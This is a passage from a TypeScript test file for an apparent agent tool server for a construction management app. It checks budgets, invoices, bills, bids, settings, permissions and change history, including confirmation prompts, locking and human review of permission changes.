      !('closedReason' in (reopenedRes.data ?? {})) &&
      reopenedOverviewJob?.closed === false &&
      !('closedAt' in (reopenedOverviewJob ?? {})),
    'update_job reopens a job, clearing closedAt/closedReason, and company_overview reflects closed=false',
  );
  check(!(await call(c, 'link_to_job', { jobId: newJob.data.id, partyId: acct.data.id, role: 'Subcontractor' })).error, 'link_to_job puts an account on a job');

  // a proposal from draft to signed
  const bud = await call(c, 'create_budget', { jobId: newJob.data.id, kind: 'Proposal', title: 'ADU shell', lines: [{ group: 'Framing', name: 'Walls', costCodeId: code, quantity: 10, unit: 'hr', unitCost: 100, markup: 25 }] });
  check(bud.data?.cost === 1000 && bud.data.price === 1250 && bud.data.status === 'Draft', 'create_budget works out cost and price');
  const budgetId = bud.data.id;
  const readBudget = async () => (await call(c, 'get_budget', { budgetId })).data;
  const budgetBefore = await readBudget();
  const notes = 'Terms\n• First\n• Second';
  const description = 'Scope\n• Work';
  const edit = { budgetId, expectedUpdated: budgetBefore.budget.updated, notes, lines: [{ id: budgetBefore.lines[0].id, description }] };
  check((await call(c, 'update_budget', { ...edit, expectedUpdated: 'stale' })).error.includes('changed'), 'reject stale edits');
  check((await call(c, 'update_budget', { ...edit, lines: [...edit.lines, { id: 'foreign', description }] })).error.includes('belong') && (await readBudget()).budget.notes === budgetBefore.budget.notes, 'reject foreign lines atomically');
  check((await call(c, 'update_budget', edit)).data?.price === 1250, 'edit both descriptions without repricing');
  const after = await readBudget();
  check(after.budget.notes === notes && JSON.stringify(after.lines) === JSON.stringify([{ ...budgetBefore.lines[0], description, preserveLineBreaks: true }]), 'preserve multiline text, IDs and other fields');
  const rendered = budgetDocument(st.db, { ...after.budget, display: { detail: 'lines', quantities: false } });
  check(documentBody(rendered).includes('bd-multiline">Scope\n• Work'), 'line breaks survive document layout');
  const scope = budgetDocument(st.db, { ...after.budget, display: { detail: 'total', quantities: false } });
  check(documentBody(scope).includes('bd-multiline">Scope\n• Work'), 'scope-only layout preserves bullet lines');
  check((await call(c, 'add_budget_lines', { budgetId: bud.data.id, lines: [{ group: 'Framing', name: 'Roof', costCodeId: 'nope', quantity: 1, unit: 'lump', unitCost: 1, markup: 0 }] })).error.includes('cost code'), 'a wrong cost code is refused');

  // an allowance on a sample draft: listed by the allowances source with its price, never its cost
  const draft = st.db.budgets.find((b) => b.status === 'Draft' && b.kind === 'Proposal')!;
  await call(c, 'add_budget_lines', { budgetId: draft.id, lines: [{ group: 'Finishes', name: 'Verify tile allowance', costCodeId: code, quantity: 1, unit: 'lump', unitCost: 6000, markup: 20, allowance: true }, { group: 'Finishes', name: 'Verify tile labor', costCodeId: code, quantity: 1, unit: 'lump', unitCost: 2000, markup: 20 }] });
  const added = st.db.budgetLines.filter((l) => l.budgetId === draft.id && l.name.startsWith('Verify tile'));
  check(added.find((l) => l.name === 'Verify tile allowance')?.allowance === true && !('allowance' in added.find((l) => l.name === 'Verify tile labor')!), 'add_budget_lines marks a line as an allowance, and saves a line without one as before');
  const allowed = await call(c, 'document_data', { jobId: draft.jobId, document: draft.id, source: 'allowances' });
  check(JSON.stringify(allowed.data?.data) === JSON.stringify({ document: `Proposal ${draft.number}`, items: [{ area: 'Finishes', name: 'Verify tile allowance', description: '', amount: '$7,200.00' }], total: '$7,200.00' }), `document_data lists the allowance at its price, not its $6,000.00 cost (${JSON.stringify(allowed.data?.data)})`);
  // a payment schedule on the new $1,250.00 proposal: refused unless it adds up, asked first, then offered as a source
  const scheduleOn = () => st.db.budgets.find((b) => b.id === bud.data.id)?.paymentSchedule;
  const short = await call(c, 'set_payment_schedule', { budgetId: bud.data.id, steps: [{ label: 'Deposit', when: 'At signing', percent: 10 }, { label: 'Framing', percent: 40 }], confirmed: true });
  check(short.error?.includes('The percents add up to 50%, not 100%.') && !scheduleOn(), `set_payment_schedule refuses payments that don't add up, saying what to fix, before anyone is asked (${short.error})`);
  check((await call(c, 'set_payment_schedule', { budgetId: bud.data.id, steps: [{ label: 'Deposit', percent: 10, amount: 100 }] })).error?.includes('exactly one of percent, amount or balance'), 'a payment with both a percent and an amount is refused');
  const steps = [{ label: 'Deposit', when: 'At signing', amount: 250 }, { label: 'Framing', when: 'When framing passes inspection', percent: 40 }, { label: 'Completion', when: 'At the final walkthrough', balance: true }];
  const askSchedule = await call(c, 'set_payment_schedule', { budgetId: bud.data.id, steps });
  check(askSchedule.data?.needsConfirmation && askSchedule.data.change.includes('Framing (When framing passes inspection) $500.00') && !scheduleOn(), `set_payment_schedule asks first, listing each payment, and changes nothing (${askSchedule.data?.change})`);
  const scheduled = await call(c, 'set_payment_schedule', { budgetId: bud.data.id, steps, confirmed: true });
  check(JSON.stringify(scheduled.data?.payments?.map((p: { amount: number }) => p.amount)) === '[250,500,500]' && scheduled.data.total === 1250 && scheduleOn()?.length === 3, `with confirmed: true it sets the schedule: $250.00, 40% and the balance (${JSON.stringify(scheduled.data?.payments)})`);
  const offered = await call(c, 'document_data', { jobId: newJob.data.id, document: bud.data.id, source: 'payment_schedule' });
  check(JSON.stringify(offered.data?.data) === JSON.stringify({ document: bud.data.label, payments: [{ label: 'Deposit', when: 'At signing', percent: '', amount: '$250.00' }, { label: 'Framing', when: 'When framing passes inspection', percent: '40%', amount: '$500.00' }, { label: 'Completion', when: 'At the final walkthrough', percent: '', amount: '$500.00' }], total: '$1,250.00' }), `document_data lists the schedule adding up to the total (${JSON.stringify(offered.data?.data)})`);
  const changeOrder = st.db.budgets.find((b) => b.kind === 'Change Order' && b.status === 'Draft')!;
  check((await call(c, 'set_payment_schedule', { budgetId: changeOrder.id, steps: [{ label: 'All', balance: true }] })).error?.includes('Only a proposal'), 'a change order gets no payment schedule');
  const ask = await call(c, 'set_budget_status', { budgetId: bud.data.id, status: 'Sent' });
  check(ask.data?.needsConfirmation && ask.data.change.includes('$1,250.00') && st.db.budgets.find((b) => b.id === bud.data.id)?.status === 'Draft', 'without a form, a status change asks first and changes nothing');
  check((await call(c, 'set_budget_status', { budgetId: bud.data.id, status: 'Sent', confirmed: true })).data?.status === 'Sent', 'with confirmed: true it goes ahead');
  check((await call(c, 'update_budget', edit)).error.includes('locked'), 'sent descriptions stay locked');
  check((await call(c, 'add_budget_lines', { budgetId: bud.data.id, lines: [{ group: 'x', name: 'y', costCodeId: code, quantity: 1, unit: 'ea', unitCost: 1, markup: 0 }] })).error.includes('locked'), 'a sent budget is locked');
  check((await call(c, 'set_budget_status', { budgetId: bud.data.id, status: 'Sent', confirmed: true })).error.includes('can move to'), 'an impossible change is refused before anyone is asked');
  check((await call(c, 'set_payment_schedule', { budgetId: bud.data.id, steps: [], confirmed: true })).error?.includes('locked') && scheduleOn()?.length === 3, "a sent proposal's payment schedule is locked");
  check((await call(c, 'approve_budget', { budgetId: bud.data.id, signedBy: 'Rita Moss', date: '2026-11-27', confirmed: true })).data?.status === 'Approved', 'approve_budget records the signature');
  const log = st.db.activity.filter((a) => a.budgetId === bud.data.id).map((a) => a.text);
  check(log.some((t) => t.includes('by Dana Cole')), 'activity says the change was made by the signed-in person');

  const countBefore = st.db.budgets.length;
  const notesBefore = st.db.notes.length;
  const missing = await call(c, 'clone_budget', { budgetId });
  const second = await call(c, 'create_budget', { jobId: newJob.data.id, kind: 'Proposal' });
  const change = await call(c, 'create_budget', { jobId: newJob.data.id, kind: 'Change Order' });
  check([missing, second, change].every(r => r.data?.status === "Draft") && st.db.notes.length === notesBefore, "drafts need no explanation and invent no context");
  for (const draft of [missing, second, change]) await call(c, "delete_draft_budget", { budgetId: draft.data.id, jobId: newJob.data.id, confirmed: true });
  const internalReason = 'Customer asked to remove painting to stay within budget.';
  const outsider = st.db.budgets.find(b => b.jobId !== newJob.data.id)!;
  const wrongPrior = await call(c, 'create_budget', { jobId: newJob.data.id, kind: 'Proposal', previousBudgetId: outsider.id, internalReason });
  check(wrongPrior.error?.includes('this job') && st.db.budgets.length === countBefore, 'a prior document from another job cannot be attached');
  const duplicate = await call(c, 'clone_budget', { budgetId, internalReason, reportedBy: 'Site meeting' });
  const reason = st.db.notes.find(n => n.body.includes(internalReason));
  check(reason?.byAgent && reason.body.includes('Site meeting') && [duplicate.data.id, budgetId, newJob.data.id].every(id => reason.about.some(r => r.id === id)), 'one internal note connects the new draft, previous proposal and job');
  check(!JSON.stringify(st.db.budgets).includes(internalReason), 'internal reasons never enter customer budget fields');
  const beforeSkip = st.db.notes.length;
  const skipped = await call(c, 'clone_budget', { budgetId, skipReason: true });
  check(skipped.data?.status === 'Draft' && st.db.notes.length === beforeSkip, 'explicitly skipping creates the copy without inventing a note');
  await call(c, 'delete_draft_budget', { budgetId: skipped.data.id, jobId: newJob.data.id, confirmed: true });
  const cleanup = { budgetId: duplicate.data.id, jobId: newJob.data.id };
  const review = await call(c, 'delete_draft_budget', cleanup);
  check(review.data?.needsConfirmation && st.db.budgets.some((b) => b.id === cleanup.budgetId), 'draft deletion asks first');
  check((await call(c, 'delete_draft_budget', { ...cleanup, jobId: 'wrong', confirmed: true })).error?.includes('job'), 'wrong job refuses deletion');
  check((await call(c, 'delete_draft_budget', { ...cleanup, budgetId: bud.data.id, confirmed: true })).error?.includes('locked'), 'approved contract is protected');
  const removed = await call(c, 'delete_draft_budget', { ...cleanup, confirmed: true });
  check(removed.data?.deleted === cleanup.budgetId && !st.db.budgets.some((b) => b.id === cleanup.budgetId) && !st.db.budgetLines.some((l) => l.budgetId === cleanup.budgetId), 'only the duplicate and its lines are removed');

  // bill it, get paid
  const inv = await call(c, 'create_invoice', { jobId: newJob.data.id });
  check(inv.data?.contract === 1250, 'create_invoice bills against the approved budget');
  check((await call(c, 'update_invoice', { invoiceId: inv.data.id, notes: 'Terms' })).data?.notes === 'Terms', 'edit draft invoice');
  const lineId = inv.data.sections[0].lines[0].lineId;
  const half = await call(c, 'set_invoice_progress', { invoiceId: inv.data.id, lines: [{ lineId, percent: 50 }] });
  check(half.data?.thisInvoice === 625, 'set_invoice_progress bills 50% of the line');
  check(!(await call(c, 'set_invoice_status', { invoiceId: inv.data.id, status: 'Sent', confirmed: true })).error, 'set_invoice_status sends it');
  check((await call(c, 'set_invoice_progress', { invoiceId: inv.data.id, lines: [{ lineId, percent: 80 }] })).error.includes('locked'), 'a sent invoice is locked');
  const paid = await call(c, 'record_payment', { invoiceId: inv.data.id, amount: 625, date: '2026-11-27', method: 'Check', reference: '1001', confirmed: true });
  check(paid.data?.status === 'Paid' && paid.data.balance === 0, 'record_payment pays the invoice off');

  // a bill from a sub, approved and paid
  const bill = await call(c, 'create_bill', { jobId: newJob.data.id, vendorId: acct.data.id, vendorRef: 'BG-77', lines: [{ description: 'Glass', costCodeId: code, amount: 400 }] });
  check(bill.data?.amount === 400 && bill.data.status === 'Draft', 'create_bill enters a draft bill');
  check((await call(c, 'update_bill', { billId: bill.data.id, lines: [{ id: bill.data.lines[0].id, description: 'Glass panels' }] })).data?.lines[0].description === 'Glass panels', 'edit bill line');
  check((await call(c, 'set_bill_status', { billId: bill.data.id, status: 'Open', confirmed: true })).data?.status === 'Open', 'set_bill_status approves it to pay');
  check((await call(c, 'record_bill_payment', { billId: bill.data.id, amount: 400, date: '2026-11-27', method: 'ACH', confirmed: true })).data?.status === 'Paid', 'record_bill_payment pays it');
  const costs = await call(c, 'job_costs', { jobId: newJob.data.id });
  check(costs.data?.totals.actual === 400 && costs.data.totals.budget === 1000, 'job costing sees the bill as actual cost against the budget');

  // bids: package, invite, send, price, award
  const pkg = await call(c, 'create_bid_package', { jobId: job.id, title: 'Glass and mirrors', costCodeId: code, items: [{ description: 'Shower glass', quantity: 2, unit: 'ea' }] });
  check(pkg.data?.status === 'Draft' && pkg.data.items.length === 1, 'create_bid_package');
  check((await call(c, 'update_bid_package', { packageId: pkg.data.id, scope: 'Glazing' })).data?.id === pkg.data.id, 'edit bid scope');
  check((await call(c, 'update_bill', { billId: bill.data.id, title: 'Late' })).error.includes('locked'), 'locked bill');
  check((await call(c, 'update_invoice', { invoiceId: inv.data.id, title: 'Late' })).error.includes('locked'), 'locked invoice');
  const invited = await call(c, 'invite_vendors', { packageId: pkg.data.id, vendorIds: [acct.data.id] });
  check(invited.data?.bids.length === 1, 'invite_vendors adds the sub');
  const compare = () => call(c, 'bid_comparison', { packageId: pkg.data.id });
  const unsent = (await compare()).data.bids[0];
  check(invited.data.bids[0].status === 'Not sent' && unsent.status === 'Not sent' && !unsent.sent, 'A vendor on the list has not yet been sent a request');
  const briefBefore = await call(c, 'brief', { about: { collection: 'jobs', id: job.id } });
  check(briefBefore.data.bidPackages.find((p: {id: string}) => p.id === pkg.data.id)?.bids[0].status === 'Not sent', 'Job brief distinguishes unsent invitations');
  check((await call(c, 'mark_bids_sent', { packageId: pkg.data.id })).data?.status === 'Out for bid', 'mark_bids_sent puts the package out for bid');
  const sentBid = (await compare()).data.bids[0];
  check(sentBid.status === 'Invited' && !!sentBid.sent, 'Sent invitations retain their status and date');
  const bidId = invited.data.bids[0].id;
  check((await call(c, 'record_bid', { bidId, amount: 1800, exclusions: 'Hardware' })).data?.bids[0].amount === 1800, 'record_bid enters the price');
  const award = await call(c, 'award_bid', { bidId, confirmed: true });
  check(award.data?.status === 'Awarded' && st.db.bills.some((b) => b.id === award.data.draftBillId && b.status === 'Draft'), 'award_bid awards it and drafts the bill');

  // forms: the person confirms (or not) in the agent
  const asked: string[] = [];
  const yes = await connect(st, { modern: true, elicit: 'accept', asked });
  const inv2 = await call(yes, 'create_invoice', { jobId: job.id });
  if (inv2.data) {
    await call(yes, 'set_invoice_progress', { invoiceId: inv2.data.id, budgets: inv2.data.sections.map((x: { budgetId: string }) => ({ budgetId: x.budgetId, percent: 100 })) });
    const sent = await call(yes, 'set_invoice_status', { invoiceId: inv2.data.id, status: 'Sent' });
    check(sent.data?.status === 'Sent' && asked.some((m) => m.includes('as Sent')), 'with forms, the person is asked in the agent and the change goes ahead');
    const no = await connect(st, { modern: true, elicit: 'decline' });
    const declined = await call(no, 'set_invoice_status', { invoiceId: inv2.data.id, status: 'Void' });
    check(declined.data?.changed === false && st.db.invoices.find((i) => i.id === inv2.data.id)?.status === 'Sent', 'when the person says no, nothing changes');
  } else check(false, `create_invoice on ${job.name}: ${inv2.error}`);

  // settings
  check(!(await call(c, 'update_my_preferences', { mode: 'dark' })).error && (await call(c, 'get_my_preferences')).data?.preferences?.look.mode === 'dark', 'personal theme round trip');
  check(Array.isArray((await call(c, 'list_backup_checkpoints')).data?.items), 'owner can list checkpoint metadata');
  const settings = await call(c, 'get_settings');
  check(settings.data?.plugins.length === PLUGIN_BASES.length && settings.data.themes.length > 0, 'get_settings lists plugins and themes');
  check((await call(c, 'set_plugin', { pluginId: 'buildtrack.jobs', on: false })).error.includes('always on'), "set_plugin won't turn off a core plugin");
  check(PLUGIN_BASES.every(p => !p.core || (p.requires ?? []).every(id => PLUGIN_BASES.some(dep => dep.id === id && dep.core))),
    'required modules only depend on required plugins');
  const erp = settings.data.plugins.filter((p: { module: string }) => p.module === 'Construction ERP');
  check(erp.length === 8 && erp.every((p: { alwaysOn: boolean; on: boolean }) => p.alwaysOn && p.on), 'all Construction ERP plugins are required');
  check((await call(c, 'set_plugin', { pluginId: 'buildtrack.bills', on: false })).error.includes('always on'), 'Bills cannot be disabled');
  const off = await call(c, 'set_plugin', { pluginId: 'buildtrack.procurement', on: false });
  check(off.data?.needsConfirmation, 'turning Procurement off needs confirmation');
  await call(c, 'set_plugin', { pluginId: 'buildtrack.procurement', on: false, confirmed: true });
  check(!(await (await connect(st)).listTools()).tools.some((t) => t.name === 'list_selections'), 'with Procurement off, the selection tools are gone on the next request');
  await call(c, 'set_plugin', { pluginId: 'buildtrack.procurement', on: true });
  check(normalizeChoices(st.db.plugins).off.length === 0, 'turning it back on needs no confirmation');
  check(Array.isArray((fake.row('c1', '$meta', 'plugins')?.data as { off?: string[] })?.off), 'set_plugin saves the plugin choices to the database');
  check((await call(c, 'set_company_theme', { theme: 'nope', confirmed: true })).error.includes('No theme'), 'set_company_theme refuses an unknown theme');
  const theme = settings.data.themes[1].id;
  check((await call(c, 'set_company_theme', { theme, mode: 'dark', confirmed: true })).data?.companyTheme.theme === theme && st.db.companyLook?.mode === 'dark', 'set_company_theme sets the company theme');
  check((await call(c, 'set_company_details', { licenceNumber: '999', confirmed: true })).data?.licenceNumber === '999', 'set_company_details changes the licence number');
  check(fake.row('c1', '$meta', 'companyLicense')?.data === '999', 'set_company_details saves the licence number to the database');
  await call(c, 'set_company_details', { name: 'Acme Builders', confirmed: true });
  check(fake.row('c1', '$meta', 'companyName')?.data === 'Acme Builders' && (await call(c, 'company_overview')).data?.company === 'Acme Builders', 'set_company_details saves the company name, and the next request reads it');
  await call(c, 'set_company_details', { licenceNumber: '', confirmed: true });
  check(!fake.row('c1', '$meta', 'companyLicense'), 'clearing the licence number deletes its row');
  check(fake.row('c1', '$meta', 'companyLook') !== undefined, 'set_company_theme saves the company theme to the database');
  await call(c, 'set_company_theme', { remove: true, confirmed: true });
  check(!fake.row('c1', '$meta', 'companyLook') && st.db.companyLook === undefined, 'removing the company theme deletes its row');
  check((await call(c, 'list_members')).data?.team.length === 2, 'list_members reads the team through the database');
  const permissions = (await call(c, 'get_permissions')).data;
  check(permissions.revision === 'current' && !permissions.enabled && !('audit' in permissions) && !('proposals' in permissions), 'permission lookup omits private review history');
  check(permissions.jobs[0].id === 'oak', 'role review exposes the job catalog');
  const roleChange = { op: 'save', id: null, name: 'Project Manager', members: [], jobIds: ['oak'], grants: [{ resource: 'jobs', action: 'read_assigned', agent: 'disabled' }] };
  const proposal = await call(c, 'propose_permissions', { revision: permissions.revision, change: roleChange });
  check(proposal.data?.proposal === 'pending' && proposal.data.changed === false && st.rpcs?.some(r => r.fn === 'propose_permissions' && r.args?.company === 'c1' && isDeepStrictEqual(r.args.change, roleChange)), 'permission proposal preserves the company, role and human review boundary');
  check((await call(c, 'propose_permissions', { revision: 'old', change: roleChange })).error.includes('Stale revision'), 'stale proposals require a fresh read');
  check(!(await c.listTools()).tools.some(t => t.name === 'apply_permissions') && !st.rpcs?.some(r => r.fn === 'apply_permissions'), 'no permission approval tool is exposed or called');
  await call(c, 'invite_member', { email: 'Sam@Example.com', role: 'admin', confirmed: true });
  check(st.rpcs?.some((r) => r.fn === 'invite_member' && r.args?.invite_email === 'sam@example.com' && r.args.invite_role === 'admin'), 'invite_member calls invite_member as the person');
  check((await call(c, 'set_member_role', { email: 'new@example.com', role: 'admin', confirmed: true })).error.includes('invite is open'), "set_member_role explains an invite isn't a member yet");
  await call(c, 'set_member_role', { email: 'dana@example.com', role: 'remove', confirmed: true });
  check(st.rpcs?.some((r) => r.fn === 'set_member_role' && r.args?.member === 'u-dana' && r.args.new_role === null), 'set_member_role removes with a null role');
  const toolInfo = (await c.listTools()).tools.find((t) => t.name === 'record_payment');

  // history: every change an agent makes says what it did and which tool did it
  const made = fake.history.filter((h) => h.change_id !== 'upload');
  const ran = [...new Set(wentAhead.slice(firstCall).filter((n) => writing.has(n)))];
  // team changes go through database functions, not records, so they aren't in history
  const silent = ran.filter((n) => !['invite_member', 'set_member_role'].includes(n) && !made.some((h) => h.context?.tool === n));
  check(ran.length >= 22 && !silent.length, `every writing tool that went ahead (${ran.length}) left history rows${silent.length ? `; none from ${silent.join(', ')}` : ''}`);
  const bare = made.filter((h) => !h.description || !h.context?.tool);
  check(made.length && !bare.length, `every history row has a description and its tool${bare.length ? `; not ${bare[0].collection} ${bare[0].record_id}` : ''}`);
  const approved = made.filter((h) => h.context?.tool === 'approve_budget');
  const entry = approved.find((h) => h.collection === 'activity')?.after as Activity | undefined;
  check(entry && approved.every((h) => h.description === `${entry.doc}: ${entry.text}`), `approve_budget is described by its activity entry ("${approved[0]?.description}")`);
  check(isDeepStrictEqual([...new Set(made.filter(h => h.context?.tool === 'create_job').map(h => h.description))].sort(), ['Created job Maple Site', 'Created job Oak Site', 'Created job Pine Street ADU']), 'create_job is described by the generic words, with the job\'s name');
  check(new Set(made.filter((h) => h.context?.tool === 'create_budget').map((h) => h.change_id)).size === 3, 'three successful create_budget calls produce exactly three change IDs');
  check(made.find((h) => h.context?.tool === 'set_budget_status')?.context?.confirmed === 'agent', 'a change confirmed with confirmed: true says so');
  check(made.find((h) => h.context?.tool === 'set_invoice_status' && h.context.confirmed === 'form'), 'a change confirmed in a form says so');
  check(made.find((h) => h.context?.tool === 'create_bill')?.context?.confirmed === undefined, 'a change nobody was asked about has no confirmation');
  console.log(`  descriptions: ${[...new Map(made.map((h) => [h.change_id, `${h.context?.tool}: ${h.description}`])).values()].join(' | ')}`);

  // saving: one call, and records that keep their place keep their sort number
  const before = { ...fake.calls };
  await call(c, 'create_job', { name: 'Glass Annex', reason: 'Glass is on a six-week lead time' });
  check(fake.calls.save_records - before.save_records === 1, 'one tool call saves in one call');
  check(fake.history.at(-1)?.context?.reason === 'Glass is on a six-week lead time' && !JSON.stringify(fake.history.at(-1)?.after).includes('six-week'), 'a reason lands in history, not in the record');
  const jobRow = fake.of('c1').find((r) => r.collection === 'jobs' && (r.data as { name: string }).name === 'Glass Annex')!;
  const lastJob = Math.max(...fake.of('c1').filter((r) => r.collection === 'jobs' && r !== jobRow).map((r) => r.sort));
  check(jobRow.sort > lastJob && jobRow.origin === 'agent', 'a new record goes at the end of its list, marked as the agent\'s');
  fake.rows.set(`c1\u0000jobs\u0000${jobRow.id}`, { ...jobRow, sort: 12345 }); // someone reorders it meanwhile
  await call(c, 'update_job', { jobId: jobRow.id, status: 'Estimating' });
  const updatedRow = fake.row('c1', 'jobs', jobRow.id)!;
  check((updatedRow.data as { status?: string }).status === 'Estimating' && updatedRow.sort === 12345, 'a changed record keeps its sort number');
  check(toolInfo?.annotations?.destructiveHint === true && JSON.stringify(toolInfo.inputSchema).includes('confirmed'), 'tools that ask first are marked and take confirmed');
  const listedTools = (await c.listTools()).tools;
  const takesReason = (t: (typeof listedTools)[number]) => 'reason' in ((t.inputSchema as { properties?: object }).properties ?? {});
  check(listedTools.every((t) => takesReason(t) === writing.has(t.name)), 'every tool that changes data takes a reason, and no other does');
}

// ── Agents read history (src/plugins/history/tools.ts, through src/core/history/query.ts) ────
{
  const st = await cloudStore({ ...store.db, plugins: undefined });
  const fake = st.cloud!;
  const c = await connect(st);
  const dana = st.db.team[0]; // dana@example.com, account u-dana in company_team
  const job = st.db.jobs[0];
  fake.by = 'u-dana';
  await call(c, 'update_job', { jobId: job.id, name: 'Renamed in the app' }); // no client id: a person in the app
  fake.clientId = 'claude';
  const made = await call(c, 'create_person', { firstName: 'Call', lastName: 'Glazier', reason: 'Glass is late' });
  fake.clientId = 'cli-laptop';
  const byCli = await call(c, 'create_person', { firstName: 'Order', lastName: 'Glass' });
  fake.clientId = 'claude';
  type Out = { id: string; who: string; memberId?: string; via: string; agent?: string; connection?: string; description: string; tool?: string; reason?: string; records: { collection: string; id: string; fields: { field: string; after: unknown }[] }[]; recordsLeftOut?: number };
  const changes = (r: { data: { changes: Out[] } | null }) => r.data?.changes ?? [];

  const own = changes(await call(c, 'record_history', { collection: 'people', id: made.data.id }));
  check(own.length === 1 && own[0].tool === 'create_person' && own[0].reason === 'Glass is late', 'record_history: the change that made the person, with its tool and reason');
  check(own[0]?.via === 'agent' && own[0].agent === 'Claude' && own[0].who === dana.name && own[0].memberId === dana.id, 'record_history: made by Claude, acting for Dana Cole');
  check(own[0]?.records[0].fields.some((f) => f.field === 'firstName' && f.after === 'Call'), 'record_history: each field before and after');
  const jobHistory = changes(await call(c, 'record_history', { collection: 'jobs', id: job.id }));
  check(jobHistory[0]?.via === 'person' && jobHistory[0].tool === 'update_job' && jobHistory.at(-1)?.who === 'Someone', 'record_history on a job: the rename in the app, then the upload nobody signed');

  const ids = (r: Out[]) => r.map((x) => x.tool);
  const madeIds = (r: Out[]) => r.map((x) => x.records[0].id);
  const byAgents = changes(await call(c, 'recent_changes', { via: 'agent' }));
  const byPeople = changes(await call(c, 'recent_changes', { via: 'person' }));
  const byCommandLine = changes(await call(c, 'recent_changes', { via: 'cli' }));
  check(madeIds(byAgents).join() === made.data.id && byAgents[0].agent === 'Claude', "recent_changes via 'agent': only the agent's change, not the CLI's");
  check(madeIds(byCommandLine).join() === byCli.data.id && byCommandLine[0].via === 'cli' && byCommandLine[0].connection === 'laptop' && !byCommandLine[0].agent, "recent_changes via 'cli': only the CLI's change, named after its connection");
  check(!ids(byPeople).includes('create_person') && ids(byPeople).includes('update_job') && byPeople.every((x) => x.via === 'person'), "recent_changes via 'person': not the agent's or the CLI's change");
  check(ids(changes(await call(c, 'recent_changes', { by: dana.name.toUpperCase() }))).join() === 'create_person,create_person,update_job', 'recent_changes by name: that member\'s changes, newest first');
  check(changes(await call(c, 'recent_changes', { by: st.db.team[1].id })).length === 0, 'recent_changes by another member: none of these');
  check((await call(c, 'recent_changes', { by: 'Nobody Here' })).error.includes(dana.name), 'recent_changes by an unknown name lists the team');
  const jobsOnly = changes(await call(c, 'recent_changes', { collection: 'jobs' }));
  check(jobsOnly[0]?.tool === 'update_job' && jobsOnly.every((x) => x.records.every((r) => r.collection === 'jobs')), 'recent_changes on one kind of record');
  check(changes(await call(c, 'recent_changes', { since: '2999-01-01' })).length === 0 && (await call(c, 'recent_changes', { since: 'soon' })).error !== '', 'recent_changes since a date, and a bad date is refused');

  // pages, and the size of one reply
  const first = await call(c, 'recent_changes', { limit: 1 });
  const second = await call(c, 'recent_changes', { limit: 1, before: first.data.before });
  check(madeIds(changes(first)).join() === byCli.data.id && madeIds(changes(second)).join() === made.data.id, "recent_changes pages back with the answer's before");
  const last = await lastChanges(fake.client, 'c1', ['claude', 'cli-laptop', 'never-used']);
  check(last.get('claude')?.description === changes(await call(c, 'record_history', { collection: 'people', id: made.data.id }))[0].description && last.get('cli-laptop')?.at !== undefined && !last.has('never-used'), "each connection's last change, from one query, and none for a connection that changed nothing");
  check((await call(c, 'recent_changes', { limit: 101 })).error !== '', 'at most 100 changes a reply');
  const upload = changes(await call(c, 'recent_changes', { limit: 100 })).find((x) => x.id === 'upload');
  check(upload?.records.length === 10 && (upload.recordsLeftOut ?? 0) > 250, `a change of many records lists 10 and counts the rest (${upload?.recordsLeftOut})`);
  fake.clientId = null;
  const long = await call(c, 'create_job', { name: 'Long address job', address: 'x'.repeat(5000) });
  const reply = await c.callTool({ name: 'record_history', arguments: { collection: 'jobs', id: long.data.id } });
  const addr = (JSON.parse(text(reply)).changes as Out[])[0].records[0].fields.find((f) => f.field === 'address')?.after;
  check(typeof addr === 'string' && addr.length < 300 && addr.endsWith('[cut: 5000 characters]') && text(reply).length < 3000, 'a long value is cut with a marker');

  // History is core: it can't be turned off, and a plugin that is off keeps its records' history hidden
  await call(c, 'set_plugin', { pluginId: 'buildtrack.procurement', on: false, confirmed: true });
  const later = await connect(st);
  const offered = (await later.listTools()).tools.map((t) => t.name);
  check(offered.includes('record_history') && offered.includes('recent_changes') && !offered.includes('list_selections'), 'with Procurement off, the history tools are still offered');
  check((await call(later, 'recent_changes', { collection: 'selections' })).error.includes('off'), "with Procurement off, its records' history is hidden");
}

// ── A retired list (RETIRED_LISTS in src/seed.ts): `docs` rows an older version left in the database ──
{
  // the database still holds one placeholder `docs` row, and a change that deleted another (as D3's loading did)
  const placeholder = (id: string, number: string) => ({ id, jobId: store.db.jobs[0].id, partyId: store.db.people[0].id, kind: 'Bid Request', number, amount: 0, status: 'Draft' });
  const left = placeholder('d1', '133-85');
  const st = await cloudStore({ ...store.db, plugins: undefined, docs: [left, placeholder('d2', '133-86')] } as unknown as Db);
  const fake = st.cloud!;
  fake.by = 'u-dana';
  await writeChanges(fake.client, 'c1', { upserts: [], deletes: [{ collection: 'docs', id: 'd2' }] }, { id: 'drop-d2', description: 'Removed a placeholder document' });
  const c = await connect(st);
  const refused = await Promise.all([
    call(c, 'list_records', { collection: 'docs' }),
    call(c, 'get_record', { collection: 'docs', id: 'd1' }),
    call(c, 'search_records', { text: '133-85', collection: 'docs' }),
  ]);
  check(refused.every((r) => r.error.includes('Invalid option') && r.error.includes('"jobs"') && !r.error.includes('"docs"')), `list_records, get_record and search_records refuse docs and list the kinds they take ("${refused[0].error.slice(0, 110)}…")`);
  const overview = await call(c, 'company_overview');
  const hits = await call(c, 'search_records', { text: '133-85' });
  check(overview.data && !('docs' in overview.data.records) && !hits.data.results.some((h: { collection: string }) => h.collection === 'docs'), 'company_overview and search_records offer no docs');
  const history = await call(c, 'record_history', { collection: 'docs', id: 'd2' });
  const recent = await call(c, 'recent_changes', { limit: 100 });
  check(history.data?.changes.map((x: { id: string }) => x.id).join() === 'drop-d2,upload' && recent.data?.changes.some((x: { id: string }) => x.id === 'drop-d2'), 'record_history and recent_changes show the old changes to docs records');
  const undo = await call(c, 'undo_change', { changeId: 'drop-d2', confirmed: true });
  check(undo.error.startsWith('Nothing to undo') && !fake.row('c1', 'docs', 'd2'), 'undo_change never puts a docs record back');
  const rowsBefore = fake.history.length;
  await call(c, 'create_job', { name: 'Glazier Annex' });
  const saved = fake.history.slice(rowsBefore);
  check(saved.length > 0 && !saved.some((h) => h.collection === 'docs') && JSON.stringify(fake.row('c1', 'docs', 'd1')?.data) === JSON.stringify(left), 'a save leaves the docs row in the database as it was: not written, not deleted');
}

// ── Saving through save_records(): batches, admin-only records, an out-of-date database ──────
{
  const items = Array.from({ length: 1200 }, (_, i) => ({ id: `p${i}`, firstName: `Person ${i}` }));
  const big = new FakeSupabase();
  await writeChanges(big.client, 'c1', diffRecords({}, { people: items } as AnyDb, new Map(), 'test'), { id: 'big', description: 'Many' });
  check(big.calls.save_records === 3 && big.of('c1').filter((r) => r.collection === 'people').length === 1200, 'a save of 1,200 rows makes 3 calls');
